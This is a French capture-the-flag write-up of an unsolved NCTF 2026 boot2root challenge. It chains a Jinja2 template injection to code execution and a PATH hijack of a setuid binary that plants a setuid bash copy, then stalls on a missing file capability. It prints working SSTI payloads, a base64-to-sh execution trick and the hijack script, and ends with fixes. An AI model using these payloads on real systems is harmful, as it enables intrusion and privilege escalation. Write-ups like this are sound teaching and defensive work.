---
title: "NCTF 2026 : boot2root-webapp (SSTI puis SUID puis capability)"
description: "De la SSTI au SUID, puis à une capability manquante : une chaîne validée aux deux tiers, bloquée à la fin. Non résolu."
date: 2026-11-30 13:20:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, pwn]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Pwn / Boot2Root / Linux (hard, 500 pts) |
| **Flag** | `NCTF{...}` (uniquement dans `/root/flag`, mode 400) |
| **Statut** | Non résolu (bloqué par un probable bug d'infrastructure) |
| **Résolu par** | **5KY11D01** |

---

![boot2root-webapp : aperçu](/assets/img/posts/nctf/nctf-boot2root-webapp-01-brief.svg){: .shadow .rounded-10 }


### Write-up de boot2root-webapp

« SnapNote » : pénétrer dans l'application, escalader jusqu'à root, lire `/root/flag`. La chaîne prévue est **SSTI puis SUID puis capability**. Les étapes 1 et 2 ont été validées ; l'étape 3 a été bloquée car la capability `cap_setuid` finale était absente sur les instances déployées (probable souci d'infra).

> Ce write-up est honnête sur l'endroit où il s'est arrêté. La chaîne côté attaquant est complète ; seul le dernier saut de privilège a échoué sur l'infrastructure.
{: .prompt-warning }

#### Étape 0 : VPN et scan

La cible `10.100.28.100` n'est joignable que via le VPN WireGuard de l'équipe. Un scan complet des ports montre un seul service :

```
8080/tcp open  http-proxy
```

#### Étape 1 : SSTI vers RCE (devenir `www`)

`/preview` rend le corps d'une note comme un gabarit Jinja2 côté serveur. Une injection de gabarit basique le confirme :

{% raw %}
```bash
curl -sk -G "http://10.100.28.100:8080/preview" --data-urlencode "note={{7*7}}"
# <div class='preview' style='padding:8px'>49</div>
```

Le serveur a calculé `7*7`, c'est donc une SSTI. Un gadget Jinja2 classique atteint `os` :

```bash
curl -sk -G "http://10.100.28.100:8080/preview" \
  --data-urlencode "note={{ cycler.__init__.__globals__.os.popen('id').read() }}"
# uid=1001(www) gid=1001(www) groups=1001(www)
```
{% endraw %}

RCE confirmé en tant que `www`. Pour éviter les cauchemars de guillemets, chaque commande était encodée en base64 et exécutée via `echo <b64>|base64 -d|sh`.

#### Étape 2 : SUID (devenir `svc`)

La recherche de binaires setuid trouve `/usr/local/bin/notebackup`, appartenant à `svc` :

```
-rwsr-xr-x 1 svc svc 16912 /usr/local/bin/notebackup
```

Sa logique concatène `argv[1]` dans une commande shell (injection de commande) et appelle `tar` sans chemin absolu (PATH hijacking). En exploitant le PATH hijack, on dépose un faux `tar` qui fait une copie setuid-svc de bash :

```bash
mkdir -p /tmp/h
printf '#!/bin/sh\ncp /bin/bash /tmp/.sb\nchmod 4755 /tmp/.sb\n' > /tmp/h/tar
chmod +x /tmp/h/tar
PATH=/tmp/h:/usr/bin:/bin /usr/local/bin/notebackup x
/tmp/.sb -p -c "id"
# uid=1001(www) gid=1001(www) euid=1002(svc) groups=1001(www)
```

On a maintenant `euid=svc`.

#### Étape 3 : capability vers root (le mur)

Le dernier saut prévu : `/opt/maint/python3` (copie exacte du Python système) est en mode `-rwxr-x---`, propriétaire `root:svc`, et porte censément `cap_setuid+ep`. Depuis `svc`, `setuid(0)` puis lire le flag. Il faut d'abord devenir pleinement `svc` (ruid et gid, pas seulement euid), car un `setuid` non-root ne change que l'euid et le binaire est réservé au groupe :

```python
import os
os.setresuid(1002, 1002, 1002)
os.execvp("sg", ["sg", "svc", "-c", "id"])
# uid=1002(svc) gid=1002(svc) groups=1002(svc),1001(www)
```

Pleinement `svc`, on lance l'interpréteur gated et on tente `setuid(0)` :

```
PermissionError: [Errno 1] Operation not permitted
```

Diagnostic : la capability n'est tout simplement pas sur le fichier.

```
getcap -r / 2>/dev/null          -> (vide)
getxattr(.../python3, security.capability) -> ENODATA (no data available)
/proc/self/status: CapPrm=0  CapEff=0  CapBnd=...a80425fb  NoNewPrivs=0
```

`cap_setuid` est autorisée dans le bounding set, mais le fichier n'a pas d'attribut `security.capability`, donc elle ne s'active jamais. Confirmé sur trois instances fraîches. L'hypothèse la plus cohérente : le conteneur tourne sur **overlayfs**, qui ne propage pas toujours `security.capability` depuis la couche basse (image), donc la capability « disparaît » dans le conteneur. Impossible de corriger de l'intérieur : poser une capability de fichier nécessite `CAP_SETFCAP` (root), ce qu'on cherche justement à obtenir.

#### La logique et les failles

Trois failles de privilèges/configuration enchaînées. (1) Une **SSTI Jinja2** : SnapNote rend le corps d'une note comme gabarit côté serveur sans isolation, d'où une RCE en tant que `www`. (2) Un **binaire SUID mal écrit** (`notebackup`, appartenant à `svc`) : injection de commande plus appel `tar` relatif (PATH hijack), faisant passer `www` à `svc`. (3) Une **capability de fichier** `cap_setuid+ep` sur un interpréteur réservé au groupe, censée permettre à `svc` de faire `setuid(0)`. La difficulté « propre » est la subtilité Unix : `setuid` vs `setresuid`, et l'acquisition du groupe `svc` via `sg` pour exécuter l'interpréteur gated.

#### Comment corriger toutes les failles

- **SSTI :** ne jamais rendre une entrée utilisateur comme gabarit. Utiliser un environnement sandboxé ou, mieux, n'afficher le texte que comme données échappées.
- **SUID `notebackup` :** ne pas construire de commande shell par concaténation ; utiliser `execve` avec un tableau d'arguments, appeler `tar` par chemin absolu, réinitialiser PATH et environnement, valider strictement les arguments, et abandonner les privilèges tôt. Idéalement supprimer le bit setuid.
- **Capability :** ne jamais accorder `cap_setuid` à un interpréteur généraliste (Python) ; c'est équivalent à donner root. Si une élévation est nécessaire, utiliser un petit binaire dédié et audité, appliquer le moindre privilège et `NoNewPrivs`.
- **Infra :** si la capability doit exister, s'assurer que le stockage du conteneur préserve `security.capability` (éviter la perte via overlayfs), sinon le challenge est insoluble, ce qui est exactement ce qui a bloqué celui-ci.


![boot2root-webapp : exécution](/assets/img/posts/nctf/nctf-boot2root-webapp-02-run.svg){: .shadow .rounded-10 }

---

*Challenge par **5KY11D01***
